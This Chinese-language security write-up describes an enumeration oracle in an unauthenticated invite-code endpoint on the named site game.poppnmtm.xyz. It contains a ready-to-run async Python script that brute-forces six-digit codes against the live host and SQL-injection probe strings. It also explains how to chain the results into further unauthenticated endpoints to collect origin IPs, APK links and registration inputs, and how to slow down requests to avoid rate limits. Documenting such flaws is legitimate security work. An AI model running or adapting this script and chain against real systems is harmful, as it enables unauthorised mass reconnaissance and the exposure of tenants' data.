# game.poppnmtm.xyz /api/public/resolve-room — 未授权 invite_code 三态 oracle

## 一句话
未认证接口用 `reason` 字段区分「码不存在 / 码存在但房间无效 / 码有效」，且有效分支回显租户
`room_code`、`room_name`、前端 `domain`。零凭据、无速率限制 → 可批量枚举全站有效邀请码与租户资产。

## 前置
- 目标站可达（HTTPS，直接 curl 即可，无需 --noproxy 的特殊处理；有平台代理时按环境走代理）
- 不需要账号 / token / Cookie / X-Session-Id / 设备指纹
- 明文 GET，无加密会话（与同站 /api/v1/player/* 的 X-Session-Id + JWE 链路不同）

## 请求
```
GET /api/public/resolve-room?invite_code=<6位数字> HTTP/1.1
Host: <TARGET>
User-Agent: Mozilla/5.0
Accept: application/json
```

## 三态判据
| 响应 | 含义 |
|---|---|
| `200 {"ok":false,"reason":"invalid_invite"}` | 码在库中不存在 |
| `200 {"ok":false,"reason":"not_found"}` | 码在库中存在，但所属房间无效/已下线 |
| `200 {"ok":true,"room_code":"<6位>","room_name":"<租户名>","domain":"<租户前端域名>","invite_code":"<6位>"}` | 有效码，且泄露租户信息 |

注意 `invalid_invite` 与 `not_found` 的区别正是 oracle 的价值：前者是「没这个码」，后者是
「这个码曾经/确实存在过」，可用于判断租户是否下线，也可用来校准字典命中率。

## 限流与注入
- 限流：120 并发 × 400 次随机 6 位码，全部 HTTP 200，无 429、无封禁，实测 ~31 rps 稳定。
- 注入：`' OR '1'='1`、`SLEEP(3)` 等探针响应与正常请求一致（同 reason），参数化查询，非 SQLi；
  同时说明 `invite_code` 只接受 6 位数字格式，非法格式直接落 invalid_invite 分支。

## 批量枚举脚本
```python
#!/usr/bin/env python3
# 零依赖之外的 httpx：pip install httpx
import asyncio, itertools, json, random, sys
import httpx

BASE = "https://game.poppnmtm.xyz"   # 按目标改
CONC = 30                            # 建议 20-40，别超
N    = 20000                         # 本次抽样条数

SEM = asyncio.Semaphore(CONC)
HITS, NOTFOUND = [], []

async def probe(client, code):
    async with SEM:
        try:
            r = await client.get(f"{BASE}/api/public/resolve-room",
                                 params={"invite_code": code}, timeout=10)
        except Exception as e:
            return
        if r.status_code != 200:
            return
        try:
            j = r.json()
        except Exception:
            return
        if j.get("ok"):
            HITS.append((code, j.get("room_code"), j.get("room_name"), j.get("domain")))
            print("[HIT]", code, j, flush=True)
        elif j.get("reason") == "not_found":
            NOTFOUND.append(code)

async def main():
    codes = set()
    if len(sys.argv) > 1:                      # 传字典文件，每行一个码
        codes = {l.strip() for l in open(sys.argv[1]) if l.strip()}
    else:                                      # 否则随机 6 位
        while len(codes) < N:
            codes.add(f"{random.randint(0, 999999):06d}")
    async with httpx.AsyncClient(http2=False, headers={
            "User-Agent": "Mozilla/5.0", "Accept": "application/json"}) as c:
        await asyncio.gather(*(probe(c, code) for code in codes))
    print(json.dumps({"hits": HITS, "not_found": NOTFOUND}, ensure_ascii=False, indent=2))

asyncio.run(main())
```

## 怎么用结果
1. 有效码表 → 直接喂同站 `/api/public/room-info?room_code=<room_code>`（该接口同样未授权），
   可拿到备用线路、APK 地址、真实源站 IP 等，做二段资产测绘。
2. `room_code` / `invite_code` 也是注册链的必需输入：
   `POST /api/v1/player/auth/register` 的 `room_code`（该实例对 ROOM001 等存在零验证注册面），
   拿到真实在营租户的 room_code 比猜 "ROOM001" 更贴近真实用户路径。
3. 枚举结果按租户聚合，可反映该平台当前在营租户规模 —— 报告中做统计即可，不要逐个点名客户。

## 失败/误判的常见原因
- 命中率为 0：6 位空间抽样太浅（本案约 0.5% 命中），加大样本或用已知真实码做过阳性对照。
- 全部 `invalid_invite`：`invite_code` 格式不对（必须 6 位数字）或站点换了参数名，
  用带真实码的请求做阳性对照再排查。
- 出现 429/403：并发太高或触发了平台风控，降到 20 并发、加 50-100ms 间隔，并确认出口 IP 未被封。
- 把 `not_found` 当无效码：会漏掉「租户已下线」这一层信息，也说明字典里有真实码。
